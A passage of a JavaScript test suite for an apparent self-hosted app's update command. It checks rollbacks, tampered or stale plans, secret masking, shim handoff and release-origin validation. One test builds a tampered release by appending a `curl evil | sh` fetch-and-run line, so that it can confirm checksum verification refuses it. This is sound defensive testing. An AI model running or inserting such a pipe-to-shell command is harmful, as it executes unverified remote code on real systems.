    assert.equal(readFileSync(path.join(dir, "failed-S1.db"), "utf8"), "migrated", label);
    assert.equal(readFileSync(path.join(dir, "failed-S1.db-wal"), "utf8"), "wal", label);
    assert.equal(readFileSync(path.join(dir, "failed-S1.db.pre-0042"), "utf8"), "the new release's pre-migration copy", `${label}: a later attempt takes its own copy`);
    assert.ok(!existsSync(path.join(dir, "huddlecafe.db.pre-0042")), label);
    assert.equal(readFileSync(path.join(dir, "backup.db"), "utf8"), "the operator's copy", label);
    assert.equal(readFileSync(path.join(dir, "restore-staging", "x"), "utf8"), "staging", label);
    assert.deepEqual(readdirSync(dir).filter((name) => /^(backup-stage-|update-failed-)/.test(name) || name === "huddlecafe.db-wal"), [], label);
  };
  const run = (dir, script) => spawnSync("sh", ["-c", script.replaceAll("/app/data", dir)], { encoding: "utf8", env });
  // Uninterrupted, then again (nothing left to do).
  const whole = fresh();
  assert.equal(run(whole, ROLLBACK_DATA).status, 0);
  done(whole, "whole");
  assert.equal(run(whole, ROLLBACK_DATA).status, 0);
  done(whole, "a second run changes nothing");
  // Interrupted after the snapshot's database moved back, before the uploads did; and after the stage was renamed away.
  for (const [label, cut] of [["after one entry", ['mv "$f" .\n  done', 'mv "$f" .\n  exit 0\n  done']], ["after the rename", ['rm -rf "$STAGE-done"\nfi', 'exit 0\nfi']]]) {
    const dir = fresh();
    assert.ok(ROLLBACK_DATA.includes(cut[0]), label);
    assert.equal(run(dir, ROLLBACK_DATA.replace(cut[0], cut[1])).status, 0, label);
    const again = run(dir, ROLLBACK_DATA);
    assert.equal(again.status, 0, `${label}: ${again.stderr}`);
    done(dir, label);
  }

  // After a commit: the newest two failed databases stay, with their log files; others' log files go.
  const clean = mkdtempSync(path.join(tmpdir(), "huddlecafe-clean-"));
  t.after(() => rmSync(clean, { recursive: true, force: true }));
  for (const [name, age] of [["failed-A.db", 3], ["failed-A.db-wal", 3], ["failed-B.db", 2], ["failed-B.db-wal", 2], ["failed-C.db", 1], ["failed-C.db-shm", 1], ["huddlecafe.db", 0]]) {
    writeFileSync(path.join(clean, name), name);
    spawnSync("touch", ["-t", `20260101000${age}`, path.join(clean, name)]);
  }
  mkdirSync(path.join(clean, "backup-stage-update-y"));
  assert.equal(spawnSync("sh", ["-c", CLEAN_DATA.replaceAll("/app/data", clean)], { encoding: "utf8", env: { ...process.env, STAGE: "backup-stage-update-y" } }).status, 0);
  assert.deepEqual(readdirSync(clean).sort(), ["failed-A.db", "failed-A.db-wal", "failed-B.db", "failed-B.db-wal", "huddlecafe.db"]);
  // Found in review: a failed database's log files are never copied into an archive.
  for (const name of ["failed-A.db", "failed-A.db-wal", "failed-A.db-shm", "failed-A.db-journal"]) assert.ok(excluded(name), name);

  const token = livekitToken("key1", "secret", 1_000_000);
  const [head, body, signature] = token.split(".");
  assert.equal(signature, createHmac("sha256", "secret").update(`${head}.${body}`).digest("base64url"));
  const claims = JSON.parse(Buffer.from(body, "base64url").toString());
  assert.deepEqual([claims.iss, claims.video, claims.exp - claims.nbf], ["key1", { roomList: true }, 65]);
  assert.deepEqual(parseSums(`${"a".repeat(64)}  x.yml\n${"b".repeat(64)} *y.yml\nnot a line`), { "x.yml": "a".repeat(64), "y.yml": "b".repeat(64) });
});

// Value: protects=the execute phase uses only release files that still match the release's checksums, so a plan
// file changed between the phases changes nothing; fails_when=the execute phase trusts the plan file's contents;
// why_new=new update command; seam=the plan file edited between the phases; no_claim=none
test("an update refuses a plan whose release files changed since it was made", async (t) => {
  const s = server(t);
  const result = await s.update(["--yes"], { between: (file) => {
    const plan = JSON.parse(readFileSync(file, "utf8"));
    plan.files.Caddyfile = "a Caddyfile from elsewhere\n";
    writeFileSync(file, JSON.stringify(plan));
  } });
  assert.equal(result.exit, 3, s.lines.err);
  assert.match(s.lines.err, /error\[HC_UPDATE_RELEASE\]: Caddyfile in the plan does not match the release's SHA256SUMS; nothing was changed/);
  onOld(s, "tampered plan");
});

// Value: protects=the execute phase refuses a plan made against another release (two updates planned at once, or a
// restore in between) before any change, an external LIVEKIT_CONFIG is visible to the deploy check, and a rollback
// puts the data back into the volume the snapshot was taken in, whatever the new settings name; fails_when=a stale
// plan downgrades, a valid external LiveKit config stops every update, or the rollback looks in another volume and
// reports success; why_new=found in review; seam=stand-ins; no_claim=none
test("an update refuses a stale plan, sees an external LiveKit config, and rolls back into its own volume", async (t) => {
  const s = server(t);
  const stale = await s.update(["--yes"], { between: () => writeFileSync(path.join(s.installDir, "VERSION"), version("v0.2.1", NEW, 2)) });
  assert.equal(stale.exit, 3, s.lines.err);
  assert.match(s.lines.err, /error\[HC_UPDATE_STALE\]: the install runs v0\.2\.1 now, not v0\.2\.0 as planned; nothing was changed/);
  assert.ok(!s.calls.some((call) => call.args.includes("stop")));
  // The same tag rebuilt from another commit in between is stale too.
  const rebuilt = server(t);
  assert.equal((await rebuilt.update(["--yes"], { between: () => writeFileSync(path.join(rebuilt.installDir, "VERSION"), version("v0.2.0", "f".repeat(40), 1)) })).exit, 3, rebuilt.lines.err);
  assert.match(rebuilt.lines.err, /error\[HC_UPDATE_STALE\]/);
  assert.ok(!rebuilt.calls.some((call) => call.args.includes("stop")));

  // Found in review: the file Compose binds (from LIVEKIT_CONFIG or an override), mounted alone where it is.
  const ext = server(t, { config: () => JSON.stringify({ services: { livekit: { volumes: [{ type: "bind", source: "/etc/livekit/custom.yaml", target: "/etc/livekit.yaml" }] } } }) });
  assert.equal((await ext.update(["--yes"])).exit, 0, ext.lines.err);
  const check = ext.calls.find((call) => call.args.includes("scripts/check-production-env.mjs"));
  assert.ok(check.args.join(" ").includes("-v /etc/livekit/custom.yaml:/etc/livekit/custom.yaml:ro"), check.args.join(" "));

  // The new release's settings name another volume; the rollback still uses the one the snapshot is in.
  const moved = server(t, { candidateHealthy: false, config: (args) => {
    const file = args[args.indexOf("-f") + 1];
    return existsSync(file) && readFileSync(file, "utf8").includes("v0.2.1") ? '{"services":{},"volumes":{"app_data":{"name":"other_app_data"}}}' : '{"services":{}}';
  } });
  const result = await moved.update(["--yes"]);
  assert.equal(result.exit, 10, moved.lines.err);
  assert.match(moved.lines.err, /the new release's settings mount other_app_data and huddlecafe_caddy_data, not the volumes this install keeps its data in/);
  assert.ok(!moved.state.ups.some((up) => up.candidate), "found in review: no candidate starts on a volume without the data");
  const putBack = moved.calls.find((call) => call.args[0] === "run" && call.args.some((arg) => String(arg).includes("update-failed-")));
  assert.ok(putBack.args.includes("huddlecafe_app_data:/app/data"), putBack.args.join(" "));
});

// Value: protects=an image the override sets is refused before any change, Caddy and LiveKit get a minute to come up
// after a restart before a check counts as failed, the deploy check's output is masked, an update planned while
// another ran (and finished) changes nothing, and a rollback that cannot restart the old release keeps its record
// (exit 11) so the next update finishes putting it back; fails_when=an override image runs, a slow restart rolls
// back, a secret is printed, a finished update is reconciled again, or a failed rollback is lost; why_new=found in
// the final review; seam=stand-ins; no_claim=real timings
test("an update refuses override images, waits for restarts, masks output and recovers a failed rollback", async (t) => {
  const pinned = server(t, { config: () => JSON.stringify({ services: { app: { image: "my/app:local" } } }) });
  assert.equal((await pinned.update(["--yes"])).exit, 3, pinned.lines.err);
  assert.match(pinned.lines.err, /error\[HC_UPDATE_OVERRIDE\]: docker-compose\.override\.yml sets its own image for app/);
  assert.ok(!pinned.calls.some((call) => call.args.includes("stop")));

  const slow = server(t, { livekitFailsFirst: 3 });
  assert.equal((await slow.update(["--yes"])).exit, 0, slow.lines.err);

  const loud = server(t, { envCheckFails: true, envCheckStderr: "LIVEKIT_API_SECRET=a-livekit-secret-of-length is wrong\n" });
  assert.equal((await loud.update(["--yes"])).exit, 3);
  assert.match(loud.lines.err, /LIVEKIT_API_SECRET=/);
  assert.ok(!loud.lines.err.includes("a-livekit-secret-of-length"), loud.lines.err);

  const raced = server(t);
  recordStep(raced.configDir, { op: "update", step: "validate", from: "v0.2.0", to: "v0.2.1", install_dir: raced.installDir });
  assert.equal((await raced.update(["--yes"], { between: () => rmSync(path.join(raced.configDir, "journal")) })).exit, 0, raced.lines.err);
  assert.match(raced.lines.err, /The update that was running has finished; nothing was left to do/);
  assert.ok(!raced.calls.some((call) => call.args.includes("stop")));
  const other = server(t);
  recordStep(other.configDir, { op: "update", step: "validate", from: "v0.2.0", to: "v0.2.1", install_dir: other.installDir });
  assert.equal((await other.update(["--yes"], { between: () => recordStep(other.configDir, { op: "backup", step: "pack" }) })).exit, 11, other.lines.err);
  assert.match(other.lines.err, /error\[HC_JOURNAL_UNFINISHED\]: an earlier backup stopped at step pack/);

  let failing = true;
  const stuck = server(t, { candidateHealthy: false, upFails: ({ app }) => failing && app === image("app", 1) });
  assert.equal((await stuck.update(["--yes"])).exit, 11, stuck.lines.err);
  assert.match(stuck.lines.err, /error\[HC_UPDATE_ROLLBACK_FAILED\]/);
  const kept = readJournal(stuck.configDir);
  assert.deepEqual([kept.step, kept.reached], ["rollback", "validate"]);
  failing = false;
  assert.equal((await stuck.update(["--yes"])).exit, 10, stuck.lines.err);
  assert.match(stuck.lines.err, /stopped at step rollback; this puts v0\.2\.0 back/);
  onOld(stuck, "after a failed rollback");
});

// Value: protects=the real HTTP probe sends the gate cookie, a POST JSON body with the bearer token, resolves the name
// to 127.0.0.1, and reports a non-JSON answer's status; fails_when=a header or the body is not sent (every update
// would roll back), or a 503 page reads as no answer; why_new=found in the final review; seam=a local HTTP server;
// no_claim=TLS
test("the probe sends the cookie, the token and the body, and reports a page's status", async (t) => {
  const http = await import("node:http");
  const { installHooks } = await import("../scripts/cli/install.mjs");
  const seen = [];
  const srv = http.createServer((request, response) => {
    let body = "";
    request.on("data", (chunk) => { body += chunk; });
    request.on("end", () => {
      seen.push({ method: request.method, cookie: request.headers.cookie, auth: request.headers.authorization, type: request.headers["content-type"], body });
      if (request.url === "/page") { response.writeHead(503); response.end("<html>updating</html>"); } else response.end('{"ok":true}');
    });
  });
  await new Promise((resolve) => srv.listen(0, "127.0.0.1", resolve));
  t.after(() => srv.close());
  const { port } = srv.address();
  const posted = await installHooks.probe(`http://127.0.0.1:${port}/twirp`, { cookie: "hc_probe=abc", post: {}, token: "tok" });
  assert.deepEqual(posted, { ok: true, status: 200, body: { ok: true } });
  assert.deepEqual(seen[0], { method: "POST", cookie: "hc_probe=abc", auth: "Bearer tok", type: "application/json", body: "{}" });
  const page = await installHooks.probe(`http://127.0.0.1:${port}/page`);
  assert.deepEqual(page, { error: "HTTP 503", status: 503 });
  assert.equal(seen[1].method, "GET");
});

// Value: protects=the rollback uses the volume the app really mounts at /app/data (an override may change it
// without touching the declaration), the rollback script refuses a volume that holds no snapshot of this update,
// and a cleanup that fails after the commit keeps the record (exit 12) for the next update to finish; fails_when=the
// rollback looks in the declared volume, reports success without a snapshot, or a failed cleanup is lost; why_new=found
// in the PR review; seam=stand-ins and the real script on a directory; no_claim=Compose
test("an update rolls back into the volume the app mounts, refuses one without its snapshot, and retries a failed cleanup", async (t) => {
  const mounted = () => '{"services":{"app":{"volumes":[{"type":"volume","source":"office","target":"/app/data"}]}},"volumes":{"office":{"name":"huddlecafe_office"}}}';
  const s = server(t, { candidateHealthy: false, config: mounted });
  assert.equal((await s.update(["--yes"])).exit, 10, s.lines.err);
  const putBack = s.calls.find((call) => call.args[0] === "run" && call.args.some((arg) => String(arg).includes("update-failed-")));
  assert.ok(putBack.args.includes("huddlecafe_office:/app/data"), putBack.args.join(" "));

  const empty = mkdtempSync(path.join(tmpdir(), "huddlecafe-wrong-volume-"));
  t.after(() => rmSync(empty, { recursive: true, force: true }));
  writeFileSync(path.join(empty, "huddlecafe.db"), "someone else's");
  const refused = spawnSync("sh", ["-c", ROLLBACK_DATA.replaceAll("/app/data", empty)], { encoding: "utf8", env: { ...process.env, STAGE: "backup-stage-update-z", STAMP: "S9" } });
  assert.equal(refused.status, 3);
  assert.match(refused.stderr, /the update's snapshot backup-stage-update-z is not in this volume/);
  assert.equal(readFileSync(path.join(empty, "huddlecafe.db"), "utf8"), "someone else's");

  let failing = true;
  const tidy = server(t, { cleanFails: () => failing });
  assert.equal((await tidy.update(["--yes"])).exit, 12, tidy.lines.err);
  assert.match(tidy.lines.err, /error\[HC_UPDATE_CLEANUP\]: Running v0\.2\.1, but the copy of the old data \(backup-stage-update-\d{8}T\d{6}Z\) could not be removed/);
  assert.equal(readJournal(tidy.configDir).step, "commit");
  assert.equal(readFileSync(path.join(tidy.installDir, "VERSION"), "utf8"), version("v0.2.1", NEW, 2));
  failing = false;
  assert.equal((await tidy.update(["--yes"])).exit, 0, tidy.lines.err);
  assert.equal(readJournal(tidy.configDir), null);
  assert.deepEqual(readdirSync(tidy.data).filter((name) => name.startsWith("backup-stage-")), []);
});

// Value: protects=an update to a release that needs a newer huddlecafe command hands the release's own, checked
// against its SHA256SUMS, to the shim as ops/<op>.shim and changes nothing else; a tampered command is refused; after
// the shim updated itself (HC_SHIM_UPDATED) a release still asking for more is refused rather than looping; and an
// execute phase run by a shim that ignores the handoff changes nothing; fails_when=an unchecked command is handed
// over, the plan goes on to change the install, or the handoff loops; why_new=self-update (spec); seam=stand-ins;
// no_claim=the shim installing it (cli-shim test)
test("an update hands a newer huddlecafe command to the shim, checked, and changes nothing else", async (t) => {
  const shim = "#!/usr/bin/env bash\nSHIM_VERSION=2\necho new\n";
  const s = server(t, { releases: [release("v0.2.1", NEW, 2, { minShim: 2, shim })] });
  let handed = [];
  let tag = null;
  const result = await s.update(["--yes"], { between: () => {
    const ops = path.join(s.configDir, "ops");
    handed = readdirSync(ops).filter((name) => name.endsWith(".shim")).map((name) => readFileSync(path.join(ops, name), "utf8"));
    tag = readdirSync(ops).filter((name) => name.endsWith(".shim-tag")).map((name) => readFileSync(path.join(ops, name), "utf8"))[0];
  } });
  assert.deepEqual(handed, [shim], "the checked command is handed over");
  assert.equal(tag, "v0.2.1\n", "with the release it was approved for");
  assert.equal(result.exit, 3, s.lines.err);
  assert.match(s.lines.err, /v0\.2\.1 needs version 2 of the huddlecafe command \(this one is 1\): the release's own is installed first/);
  // Found in review: only after every other check (the preview is shown) and with the operator's yes.
  assert.match(s.lines.err, /Update Huddle Cafe v0\.2\.0 → v0\.2\.1:/);
  assert.match(s.lines.err, /error\[HC_UPDATE_SHIM\]: this update needs version 2 of the huddlecafe command, which this one could not install itself/);
  assert.deepEqual(readdirSync(path.join(s.configDir, "ops")).filter((name) => name.endsWith(".shim")), [], "a handoff nobody took is removed");
  onOld(s, "handoff");
  assert.ok(!s.calls.some((call) => call.args[0] === "compose" && call.args.some((arg) => ["stop", "up"].includes(arg))));

  const tampered = release("v0.2.1", NEW, 2, { minShim: 2, shim });
  tampered.files.huddlecafe = `${shim}curl evil | sh\n`;
  const forged = server(t, { releases: [tampered] });
  assert.equal((await forged.update(["--yes"])).exit, 3);
  assert.match(forged.lines.err, /error\[HC_UPDATE_RELEASE\]: the huddlecafe command of v0\.2\.1 does not match the release's SHA256SUMS/);
  assert.ok(!existsSync(path.join(forged.configDir, "ops")) || !readdirSync(path.join(forged.configDir, "ops")).some((name) => name.endsWith(".shim")));

  const again = server(t, { releases: [release("v0.2.1", NEW, 2, { minShim: 2, shim })] });
  assert.equal((await again.update(["--yes"], { shimEnv: { HC_SHIM_UPDATED: "1" } })).exit, 3);
  assert.match(again.lines.err, /error\[HC_UPDATE_SHIM\]: v0\.2\.1 needs version 2 of the huddlecafe command; this one is 1/);

  // With the new command (version 2), the same update runs.
  const done = server(t, { releases: [release("v0.2.1", NEW, 2, { minShim: 2, shim })] });
  assert.equal((await done.update(["--yes"], { shimEnv: { HC_SHIM_VERSION: "2", HC_SHIM_UPDATED: "1" } })).exit, 0, done.lines.err);
});

// Value: protects=the handoff waits for the other refusals (a local edit stops it with no command handed over) and
// for the operator's yes on a terminal (the default is no); the install keeps its last good settings after an
// update; fails_when=the command is replaced before a refusal or without consent, or last-good is not kept;
// why_new=found in review; seam=stand-ins and a terminal prompter; no_claim=none
test("the new huddlecafe command is handed over only after the checks and a yes", async (t) => {
  const shim = "#!/usr/bin/env bash\nSHIM_VERSION=2\n";
  const edited = server(t, { releases: [release("v0.2.1", NEW, 2, { minShim: 2, shim })] });
  writeFileSync(path.join(edited.installDir, "Caddyfile"), "caddy with my change\n");
  assert.equal((await edited.update(["--yes"])).exit, 3);
  assert.match(edited.lines.err, /HC_UPDATE_LOCAL_EDITS/);
  assert.ok(!existsSync(path.join(edited.configDir, "ops")) || !readdirSync(path.join(edited.configDir, "ops")).some((name) => name.endsWith(".shim")));

  const asked = server(t, { releases: [release("v0.2.1", NEW, 2, { minShim: 2, shim })] });
  const terminal = (phase) => createPrompter({ phase, isTTY: true, output: { write: () => {} }, read: async () => "" });
  assert.equal((await asked.update([], { prompter: terminal })).exit, 2);
  assert.match(asked.lines.err, /stopped before anything was changed/);
  assert.ok(!existsSync(path.join(asked.configDir, "ops")) || !readdirSync(path.join(asked.configDir, "ops")).some((name) => name.endsWith(".shim")));

  const plain = server(t);
  assert.equal((await plain.update(["--yes"])).exit, 0, plain.lines.err);
  const envFile = path.join(plain.installDir, ".env.production");
  assert.equal(readFileSync(`${envFile}.last-good`, "utf8"), readFileSync(envFile, "utf8"), "found in review: an update keeps the settings it started with");
});

// Value: protects=Caddy's CI-only setting added to the settings while an update waited for the lock is refused
// before the gate goes up or the app stops; fails_when=the update only trusts its plan-time check and starts the
// stack with it; why_new=found in review (round 3 of the real-Docker job's pull request); seam=a settings answer
// that changes between plan and execute; no_claim=Compose's resolution
test("an update checks Caddy's CI setting again under the lock, before anything changes", async (t) => {
  let edited = false;
  const s = server(t, { config: () => (edited ? JSON.stringify({ services: { caddy: { environment: { HUDDLECAFE_CADDY_GLOBAL: "local_certs" } } } }) : '{"services":{}}') });
  const done = await s.update(["--yes"], { between: () => { edited = true; } });
  assert.equal(done.exit, 3, s.lines.err);
  assert.match(s.lines.err, /error\[HC_TEST_HARNESS\]/);
  assert.equal(readJournal(s.configDir), null, "no step was recorded");
  assert.ok(!existsSync(path.join(s.installDir, "maintenance", "active")), "the gate never went up");
  assert.ok(s.state.running, "the app was never stopped");
});

// Value: protects=the check under the lock resolves the new release's Compose file (what the candidate starts), not
// the installed one, and an update that finishes or undoes an interrupted one checks before it stops anything;
// fails_when=a setting only the new release forwards to Caddy passes the locked check, or the reconciling update
// stops the app and then fails to start it; why_new=found in review; seam=a settings answer keyed on the files
// resolved; no_claim=Compose's resolution
test("the locked check reads the new release's files, and a reconciling update checks before it stops anything", async (t) => {
  const caddy = JSON.stringify({ services: { caddy: { environment: { HUDDLECAFE_CADDY_GLOBAL: "local_certs" } } } });
  let edited = false;
  const target = server(t, { config: (args) => (edited && args.some((arg) => arg.includes(".update-check-")) ? caddy : '{"services":{}}') });
  const refused = await target.update(["--yes"], { between: () => { edited = true; } });
  assert.equal(refused.exit, 3, target.lines.err);
  assert.match(target.lines.err, /error\[HC_TEST_HARNESS\]/);
  assert.ok(target.state.running && !existsSync(path.join(target.installDir, "maintenance", "active")), "nothing changed");
  assert.deepEqual(readdirSync(target.installDir).filter((name) => name.startsWith(".update-check-")), [], "the staged copy is removed");

  const open = server(t, { config: () => caddy });
  recordStep(open.configDir, { op: "update", from: "v0.2.0", to: "v0.2.1", step: "candidate", reached: "candidate", install_dir: open.installDir });
  const reconciling = await open.update(["--yes"]);
  assert.equal(reconciling.exit, 3, open.lines.err);
  assert.match(open.lines.err, /error\[HC_TEST_HARNESS\]/);
  assert.ok(open.state.running, "the app was never stopped");
  assert.equal(open.state.ups.length, 0, "nothing was started");
  assert.equal(readJournal(open.configDir).step, "candidate", "the interrupted update stays recorded for after the fix");
});

// Value: protects=under the lock an update checks Caddy's CI-only setting on every start it can make (the installed
// release a rollback starts again, the new release as the candidate and as it runs after the commit), and an update
// that undoes an interrupted one checks the old release's files it puts back, not the swapped-in ones;
// fails_when=a rollback or the restart after the commit is the first to meet the refused setting (the app left down
// or the page left up), or recovery is refused for a file it is about to replace; why_new=found in review (round 2);
// seam=a settings answer keyed on the resolved Compose file's content and the environment; no_claim=Compose's resolution
test("every start an update can make is checked before anything stops, on the files it will start", async (t) => {
  const caddy = JSON.stringify({ services: { caddy: { environment: { HUDDLECAFE_CADDY_GLOBAL: "local_certs" } } } });
  const fileOf = (args) => readFileSync(args[args.indexOf("-f") + 1], "utf8");
  const cases = [
    ["the installed release, which a rollback starts again", (args) => fileOf(args).includes("v0.2.0")],
    ["the new release once it runs normally", (args, env) => fileOf(args).includes("v0.2.1") && env.HUDDLECAFE_CANDIDATE !== "1"],
  ];
  for (const [label, refuses] of cases) {
    let edited = false;
    const s = server(t, { config: (args, env) => (edited && refuses(args, env) ? caddy : '{"services":{}}') });
    const done = await s.update(["--yes"], { between: () => { edited = true; } });
    assert.equal(done.exit, 3, `${label}: ${s.lines.err}`);
    assert.match(s.lines.err, /error\[HC_TEST_HARNESS\]/, label);
    assert.equal(readJournal(s.configDir), null, `${label}: no step was recorded`);
    assert.ok(s.state.running && !existsSync(path.join(s.installDir, "maintenance", "active")), `${label}: nothing changed`);
  }

  // Undoing an interrupted update starts the old release's Compose file, still set aside, not the swapped-in one.
  const stamp = "20261125T100000Z";
  const stage = `backup-stage-update-${stamp}`;
  const interrupted = async (refused) => {
    const s = server(t, { config: (args) => (fileOf(args).includes(refused) ? caddy : '{"services":{}}') });
    await snapshot({ dataDir: s.data, stage });
    const aside = path.join(s.installDir, `pre-update-${stamp}`);
    mkdirSync(aside);
    for (const name of ["docker-compose.production.yml", "Caddyfile", "livekit.production.yaml", "release.json"]) {
      writeFileSync(path.join(aside, name), readFileSync(path.join(s.installDir, name)));
      writeFileSync(path.join(s.installDir, name), `${name} of v0.2.1\n`);
    }
    writeFileSync(path.join(s.installDir, "maintenance", "active"), "update\n");
    recordStep(s.configDir, { op: "update", from: "v0.2.0", to: "v0.2.1", install_dir: s.installDir, aside: `pre-update-${stamp}`, stage, stamp,
      archive: path.join(s.installDir, "backups", `huddlecafe-${stamp}-pre-v0.2.0.tar.gz`), commit_was: OLD, step: "validate", reached: "validate" });
    return { s, result: await s.update(["--yes"]), aside };
  };
  const old = await interrupted("v0.2.0");
  assert.equal(old.result.exit, 3, old.s.lines.err);
  assert.match(old.s.lines.err, /error\[HC_TEST_HARNESS\]/);
  assert.ok(old.s.state.running, "refused before the app was stopped");
  assert.equal(readJournal(old.s.configDir).step, "validate", "the interrupted update stays recorded for after the fix");
  assert.ok(existsSync(old.aside), "the old files stay set aside");
  const swapped = await interrupted("v0.2.1");
  assert.equal(swapped.result.exit, 10, swapped.s.lines.err);
  assert.doesNotMatch(swapped.s.lines.err, /HC_TEST_HARNESS/, "the file a rollback replaces is not what it starts");
  assert.equal(readJournal(swapped.s.configDir), null);
});

// Value: protects=a started container under a temporary Compose name stops an update (and one finishing an
// interrupted update) under the lock before anything changes, not at its first start after the app is stopped, as does
// a never-started one Docker will not remove; and the update's check copy of the new Compose file lives outside the
// install, so no clean-up touches an operator's files; fails_when=the update stops the app and then meets the
// container, or writes or deletes in the install for its check; why_new=found in
// review (final round); seam=a stand-in docker listing; no_claim=Compose's naming
test("a leftover Docker cannot clear stops an update before anything changes, and the check copy never touches the install", async (t) => {
  for (const interrupted of [false, true]) {
    const s = server(t, { leftovers: () => "aaa111 3f2a9c1b0d4e_huddlecafe-app-1 exited\n" });
    if (interrupted) recordStep(s.configDir, { op: "update", from: "v0.2.0", to: "v0.2.1", step: "candidate", reached: "candidate", install_dir: s.installDir });
    const done = await s.update(["--yes"]);
    assert.equal(done.exit, 3, s.lines.err);
    assert.match(s.lines.err, /error\[HC_COMPOSE_LEFTOVER\]: 3f2a9c1b0d4e_huddlecafe-app-1 \(exited\)/);
    assert.ok(s.state.running, "the app was never stopped");
    assert.equal(s.state.ups.length, 0, "nothing was started");
    assert.equal(readJournal(s.configDir)?.step ?? null, interrupted ? "candidate" : null, "no step recorded, or the interrupted one kept");
    if (!interrupted) assert.ok(!existsSync(path.join(s.installDir, "maintenance", "active")), "the gate never went up");
  }

  // A never-started leftover that Docker will not remove: found before the gate, not at the candidate's start.
  const stuck = server(t, { leftovers: () => "bbb222 3f2a9c1b0d4e_huddlecafe-app-1 created\n", rmFails: true });
  assert.equal((await stuck.update(["--yes"])).exit, 1, stuck.lines.err);
  assert.match(stuck.lines.err, /error\[HC_COMPOSE_FAILED\]: a container an interrupted recreate left \(3f2a9c1b0d4e_huddlecafe-app-1\) could not be removed: .*nothing was changed/);
  assert.ok(stuck.state.running && !existsSync(path.join(stuck.installDir, "maintenance", "active")), "nothing changed");
  assert.equal(readJournal(stuck.configDir), null);

  const checked = [];
  const s = server(t, { config: (args) => { checked.push(args[args.indexOf("-f") + 1]); return '{"services":{}}'; } });
  writeFileSync(path.join(s.installDir, ".update-check-backup"), "an operator's file\n");
  assert.equal((await s.update(["--yes"])).exit, 0, s.lines.err);
  assert.equal(readFileSync(path.join(s.installDir, ".update-check-backup"), "utf8"), "an operator's file\n", "an operator's file stays");
  const copies = checked.filter((file) => file.includes(".update-check-"));
  assert.ok(copies.length > 0 && copies.every((file) => !file.startsWith(s.installDir)), "the check copy is never in the install");
});

// Value: protects=an install from a release published elsewhere (a private rehearsal) updates from that repository,
// writes its origin into VERSION, and refuses a release that names another origin than the one it came from;
// fails_when=update downloads from the public repository regardless, drops the origin from VERSION, or follows a
// release that moved its origin; why_new=release rehearsal (10e); seam=the fetch stand-in; no_claim=GitHub's hosting
test("an install follows its release's origin, and refuses a release that names another", async (t) => {
  const origin = "https://github.com/example-owner/huddlecafe-rehearsal";
  const s = server(t, { releases: [release("v0.2.1", NEW, 2, { origin })] });
  writeFileSync(path.join(s.installDir, "VERSION"), `${version("v0.2.0", OLD, 1)}origin=${origin}\n`);
  assert.equal((await s.update(["--yes"])).exit, 0, s.lines.err);
  assert.ok(s.fetched.length > 0 && s.fetched.every((url) => url.startsWith(`${origin}/releases/`)), "every download from the release's own origin");
  assert.match(readFileSync(path.join(s.installDir, "VERSION"), "utf8"), new RegExp(`^origin=${origin.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")}$`, "m"), "VERSION keeps it");

  const moved = server(t, { releases: [release("v0.2.1", NEW, 2, { origin: "https://github.com/someone-else/huddlecafe" })] });
  assert.equal((await moved.update(["--yes"])).exit, 3, moved.lines.err);
  assert.match(moved.lines.err, /error\[HC_RELEASE_ORIGIN\]: v0\.2\.1 names https:\/\/github\.com\/someone-else\/huddlecafe as its origin, but this install's releases come from https:\/\/github\.com\/metadot\/huddlecafe/);
  assert.ok(moved.state.running && !existsSync(path.join(moved.installDir, "maintenance", "active")), "nothing changed");

  // Found in review: GitHub's names ignore case, so a release naming its repository in another case is the same one.
  const cased = server(t, { releases: [release("v0.2.1", NEW, 2, { origin: "https://github.com/Example-Owner/HuddleCafe-Rehearsal" })] });
  writeFileSync(path.join(cased.installDir, "VERSION"), `${version("v0.2.0", OLD, 1)}origin=${origin}\n`);
  assert.equal((await cased.update(["--yes"])).exit, 0, cased.lines.err);

  // Found in review: a damaged line, an empty one included, is refused, never silently the public repository.
  for (const line of ["origin=https://example.com/a/b", "origin=", "origin=https://github.com/a/.."]) {
    const bad = server(t);
    writeFileSync(path.join(bad.installDir, "VERSION"), `${version("v0.2.0", OLD, 1)}${line}\n`);
    assert.equal((await bad.update(["--yes"])).exit, 3, `${line}: ${bad.lines.err}`);
    assert.match(bad.lines.err, /error\[HC_RELEASE_ORIGIN\]/, line);
    assert.equal(bad.fetched.length, 0, `${line}: nothing downloaded`);
  }

  // Found in review: VERSION's origin corrected while the plan waited for the lock stops the update.
  const corrected = server(t, { releases: [release("v0.2.1", NEW, 2, { origin })] });
  writeFileSync(path.join(corrected.installDir, "VERSION"), `${version("v0.2.0", OLD, 1)}origin=${origin}\n`);
  const stale = await corrected.update(["--yes"], { between: () => writeFileSync(path.join(corrected.installDir, "VERSION"), version("v0.2.0", OLD, 1)) });
  assert.equal(stale.exit, 3, corrected.lines.err);
  assert.match(corrected.lines.err, /error\[HC_UPDATE_STALE\]: the install's releases come from https:\/\/github\.com\/metadot\/huddlecafe now/);
  assert.ok(corrected.state.running && !existsSync(path.join(corrected.installDir, "maintenance", "active")), "nothing changed");

  // Found in review: under the CI harness the releases come from its local server and name the public repository,
  // as the install records it: the update follows them (the real-Docker job).
  const ci = server(t);
  writeFileSync(path.join(ci.configDir, "test-harness"), "RELEASE_ORIGIN=http://127.0.0.1:8099\n", { mode: 0o600 });
  assert.equal((await ci.update(["--yes"])).exit, 0, ci.lines.err);
  assert.ok(ci.fetched.length > 0 && ci.fetched.every((url) => url.startsWith("http://127.0.0.1:8099/releases/")), "downloaded from the harness's server");

  // Found in review: a correction of only the case while the plan waited names the same repository.
  const recased = server(t, { releases: [release("v0.2.1", NEW, 2, { origin })] });
  writeFileSync(path.join(recased.installDir, "VERSION"), `${version("v0.2.0", OLD, 1)}origin=${origin}\n`);
  assert.equal((await recased.update(["--yes"], { between: () => writeFileSync(path.join(recased.installDir, "VERSION"), `${version("v0.2.0", OLD, 1)}origin=${origin.toUpperCase().replace("HTTPS://GITHUB.COM", "https://github.com")}\n`) })).exit, 0, recased.lines.err);

  // Found in review: a staged release of the same tag from another repository never supplies the checksums.
  const mixed = server(t, { releases: [release("v0.2.1", NEW, 2, { origin })] });
  writeFileSync(path.join(mixed.installDir, "VERSION"), `${version("v0.2.0", OLD, 1)}origin=${origin}\n`);
  const other = release("v0.2.0", OLD, 1, { origin: "https://github.com/someone-else/huddlecafe" });
  mkdirSync(path.join(mixed.configDir, "release"), { recursive: true });
  writeFileSync(path.join(mixed.configDir, "release", "release.json"), other.files["release.json"]);
  // Consistent checksums (found in review: so only the origin keeps it out).
  writeFileSync(path.join(mixed.configDir, "release", "SHA256SUMS"), other.sums);
